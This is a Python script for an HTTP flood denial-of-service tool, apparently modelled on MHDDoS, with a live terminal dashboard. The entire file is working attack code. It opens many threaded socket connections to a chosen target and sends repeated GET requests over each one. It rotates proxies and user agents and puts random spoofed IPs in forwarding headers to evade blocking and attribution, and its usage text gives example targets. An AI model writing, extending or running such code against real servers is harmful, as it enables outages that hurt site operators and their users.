#!/usr/bin/env python3
"""
HTTP Flood Tool with TUI - Based on MHDDoS architecture
Socket-based flooding with rich terminal interface
"""
import sys
import socket
import ssl
import time
import random
import threading
from urllib.parse import urlparse
from rich.console import Console
from rich.live import Live
from rich.table import Table
from rich.panel import Panel
from rich.layout import Layout
from rich import box

# Configuration
DEFAULT_THREADS = 100
DEFAULT_TIMEOUT = 0.9
RPC = 100  # Requests per connection

# User-Agent rotation
USER_AGENTS = [
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36',
    'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 Safari/605.1.15',
    'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36',
    'Mozilla/5.0 (iPhone; CPU iPhone OS 17_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 Mobile/15E148 Safari/604.1',
]

class Stats:
    """Thread-safe statistics counter"""
    def __init__(self):
        self.requests = 0
        self.errors = 0
        self.lock = threading.Lock()
    
    def add_request(self, count=1):
        with self.lock:
            self.requests += count
    
    def add_error(self):
        with self.lock:
            self.errors += 1
    
    def get(self):
        with self.lock:
            return self.requests, self.errors

class HttpFlood:
    def __init__(self, url, threads=DEFAULT_THREADS, proxy_file=None):
        self.url = url
        self.parsed = urlparse(url)
        self.threads = threads
        self.running = False
        
        # Resolve target - support raw IP:PORT format
        if self.parsed.hostname:
            # Proper URL format
            self.host = self.parsed.hostname
            self.port = self._get_port()
        else:
            # Raw IP or IP:PORT format (e.g., "192.168.1.1:80")
            if ':' in url and not url.startswith('http'):
                self.host, port_str = url.rsplit(':', 1)
                self.port = int(port_str)
            else:
                self.host = url.replace('http://', '').replace('https://', '').split('/')[0].split(':')[0]
                self.port = 80
        
        # Check if host is already an IP
        try:
            socket.inet_aton(self.host)
            self.ip = self.host
        except socket.error:
            # It's a hostname, resolve it
            try:
                self.ip = socket.gethostbyname(self.host)
            except socket.gaierror as e:
                print(f"[!] Cannot resolve {self.host}: {e}")
                sys.exit(1)
        
        # Load proxies
        self.proxies = []
        if proxy_file:
            self.proxies = self._load_proxies(proxy_file)
        
        # Stats
        self.stats = Stats()
        self.start_time = None
        
        # SSL context (reused)
        self.ssl_context = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
        self.ssl_context.check_hostname = False
        self.ssl_context.verify_mode = ssl.CERT_NONE
        
    def _get_port(self):
        if self.parsed.port:
            return self.parsed.port
        # Default ports based on scheme
        if self.parsed.scheme == 'https':
            return 443
        elif self.parsed.scheme == 'http':
            return 80
        else:
            return 80  # Default to HTTP
    
    def _load_proxies(self, filename):
        try:
            with open(filename, 'r') as f:
                proxies = []
                for line in f:
                    line = line.strip()
                    if line and not line.startswith('#'):
                        if '://' in line:
                            line = line.split('://', 1)[1]
                        parts = line.split(':')
                        if len(parts) == 2:
                            proxies.append((parts[0], int(parts[1])))
                return proxies
        except Exception:
            return []
    
    def _spoof_ip(self):
        """Generate random IP for spoofing headers"""
        return f"{random.randint(1,255)}.{random.randint(0,255)}.{random.randint(0,255)}.{random.randint(1,254)}"
    
    def _build_request(self):
        """Build raw HTTP GET request with spoofed headers"""
        path = self.parsed.path or '/'
        if self.parsed.query:
            path += '?' + self.parsed.query
        
        # Use Host header value - IP if direct IP, hostname if URL
        host_header = self.host if self.parsed.hostname else self.ip
        
        spoof = self._spoof_ip()
        
        req = f"GET {path} HTTP/1.1\r\n"
        req += f"Host: {host_header}\r\n"
        req += f"User-Agent: {random.choice(USER_AGENTS)}\r\n"
        req += "Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8\r\n"
        req += "Accept-Language: en-US,en;q=0.9\r\n"
        req += "Accept-Encoding: gzip, deflate, br\r\n"
        req += "Cache-Control: max-age=0\r\n"
        req += "Connection: keep-alive\r\n"
        req += "Upgrade-Insecure-Requests: 1\r\n"
        req += "Sec-Fetch-Dest: document\r\n"
        req += "Sec-Fetch-Mode: navigate\r\n"
        req += "Sec-Fetch-Site: none\r\n"
        req += "Sec-Fetch-User: ?1\r\n"
        req += "Sec-Gpc: 1\r\n"
        req += "Pragma: no-cache\r\n"
        req += f"X-Forwarded-For: {spoof}\r\n"
        req += f"X-Real-IP: {spoof}\r\n"
        req += f"Client-IP: {spoof}\r\n"
        req += f"Via: {spoof}\r\n"
        req += f"X-Forwarded-Host: {host_header}, 1.1.1.1\r\n"
        req += "X-Forwarded-Proto: Http\r\n"
        req += "\r\n"
        return req.encode()
    
    def _open_connection(self, proxy=None):
        """Open socket connection with proper options"""
        try:
            if proxy:
                # Connect via proxy
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
                sock.settimeout(DEFAULT_TIMEOUT)
                sock.connect(proxy)
                
                # CONNECT for HTTPS
                if self.parsed.scheme == 'https':
                    connect = f"CONNECT {self.host}:{self.port} HTTP/1.1\r\nHost: {self.host}:{self.port}\r\n\r\n"
                    sock.sendall(connect.encode())
                    sock.recv(4096)  # Discard proxy response
            else:
                # Direct connection
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
                sock.settimeout(DEFAULT_TIMEOUT)
                sock.connect((self.ip, self.port))
            
            # Wrap SSL if HTTPS
            if self.parsed.scheme == 'https':
                sock = self.ssl_context.wrap_socket(sock, server_hostname=self.host)
            
            return sock
            
        except Exception:
            raise
    
    def _send(self):
        """Single attack iteration - open connection and flood"""
        proxy = random.choice(self.proxies) if self.proxies else None
        sock = None
        
        try:
            sock = self._open_connection(proxy)
            payload = self._build_request()
            
            # Send multiple requests on same connection
            for _ in range(RPC):
                if not self.running:
                    break
                try:
                    sock.sendall(payload)
                    self.stats.add_request()
                except:
                    break
                    
        finally:
            if sock:
                try:
                    sock.close()
                except:
                    pass
    
    def _worker(self):
        """Worker thread with error handling and backoff"""
        while self.running:
            try:
                self._send()
            except Exception:
                self.stats.add_error()
                time.sleep(0.1)  # Backoff on error
    
    def _generate_table(self, rps, requests, errors, elapsed):
        """Generate rich table for display"""
        table = Table(box=box.ROUNDED, show_header=True, header_style="bold cyan")
        table.add_column("Metric", style="green", width=20)
        table.add_column("Value", style="yellow", width=20)
        
        table.add_row("Target", self.url)
        table.add_row("Host", f"{self.host}:{self.port}")
        table.add_row("IP", self.ip)
        table.add_row("Threads", str(self.threads))
        if self.proxies:
            table.add_row("Proxies", str(len(self.proxies)))
        table.add_row("", "")
        table.add_row("Status", "[green]RUNNING[/green]")
        table.add_row("Elapsed", f"{int(elapsed)}s")
        table.add_row("", "")
        table.add_row("RPS", f"[bold cyan]{rps:,}[/bold cyan]")
        table.add_row("Total Requests", f"[bold green]{requests:,}[/bold green]")
        table.add_row("Errors", f"[bold red]{errors:,}[/bold red]")
        
        success_rate = ((requests - errors) / requests * 100) if requests > 0 else 0
        table.add_row("Success Rate", f"{success_rate:.1f}%")
        
        return Panel(table, title="[bold magenta]HTTP Flood[/bold magenta]", border_style="magenta")
    
    def start(self):
        """Start the attack with TUI"""
        console = Console()
        
        self.running = True
        self.start_time = time.time()
        
        # Spawn worker threads
        workers = []
        for _ in range(self.threads):
            t = threading.Thread(target=self._worker, daemon=True)
            t.start()
            workers.append(t)
        
        # Live display
        last_time = time.time()
        last_count = 0
        
        try:
            with Live(console=console, refresh_per_second=4) as live:
                while self.running:
                    time.sleep(0.25)
                    
                    now = time.time()
                    elapsed_interval = now - last_time
                    elapsed_total = now - self.start_time
                    
                    requests, errors = self.stats.get()
                    rps = int((requests - last_count) / elapsed_interval) if elapsed_interval > 0 else 0
                    
                    if elapsed_interval >= 1.0:
                        last_time = now
                        last_count = requests
                    
                    table = self._generate_table(rps, requests, errors, elapsed_total)
                    live.update(table)
                    
        except KeyboardInterrupt:
            self.running = False
            time.sleep(1)
            
            requests, errors = self.stats.get()
            elapsed = time.time() - self.start_time
            avg_rps = int(requests / elapsed) if elapsed > 0 else 0
            
            console.print("\n[bold yellow]Attack stopped[/bold yellow]")
            console.print(f"Duration: {elapsed:.1f}s")
            console.print(f"Total requests: [green]{requests:,}[/green]")
            console.print(f"Errors: [red]{errors:,}[/red]")
            console.print(f"Average RPS: [cyan]{avg_rps:,}[/cyan]")

def main():
    if len(sys.argv) < 2:
        print("Usage: python3 flood.py <target> [threads] [--proxy file]")
        print()
        print("Target formats:")
        print("  - URL:        https://example.com")
        print("  - IP:         192.168.1.1")
        print("  - IP:PORT:    192.168.1.1:8080")
        print()
        print("Examples:")
        print("  python3 flood.py https://example.com 200")
        print("  python3 flood.py 192.168.1.1:80 500")
        print("  python3 flood.py 10.0.0.1 100 --proxy proxies.txt")
        sys.exit(1)
    
    url = sys.argv[1]
    # Ensure URL has scheme if it's not an IP address
    if not url.startswith('http://') and not url.startswith('https://'):
        # Check if it looks like IP:PORT or just IP
        if ':' not in url or url.count(':') > 1:
            # It's a hostname, add http://
            if '.' in url:  # Has dots, might be domain
                try:
                    # Try to parse as IP
                    parts = url.split(':')[0]
                    socket.inet_aton(parts)
                    # It's an IP, leave as-is
                except socket.error:
                    # It's a hostname, add scheme
                    url = 'http://' + url
            else:
                url = 'http://' + url
    
    threads = DEFAULT_THREADS
    proxy_file = None
    
    i = 2
    while i < len(sys.argv):
        if sys.argv[i].isdigit():
            threads = int(sys.argv[i])
        elif sys.argv[i] == '--proxy' and i + 1 < len(sys.argv):
            proxy_file = sys.argv[i + 1]
            i += 1
        i += 1
    
    flooder = HttpFlood(url, threads, proxy_file)
    flooder.start()

if __name__ == "__main__":
    main()
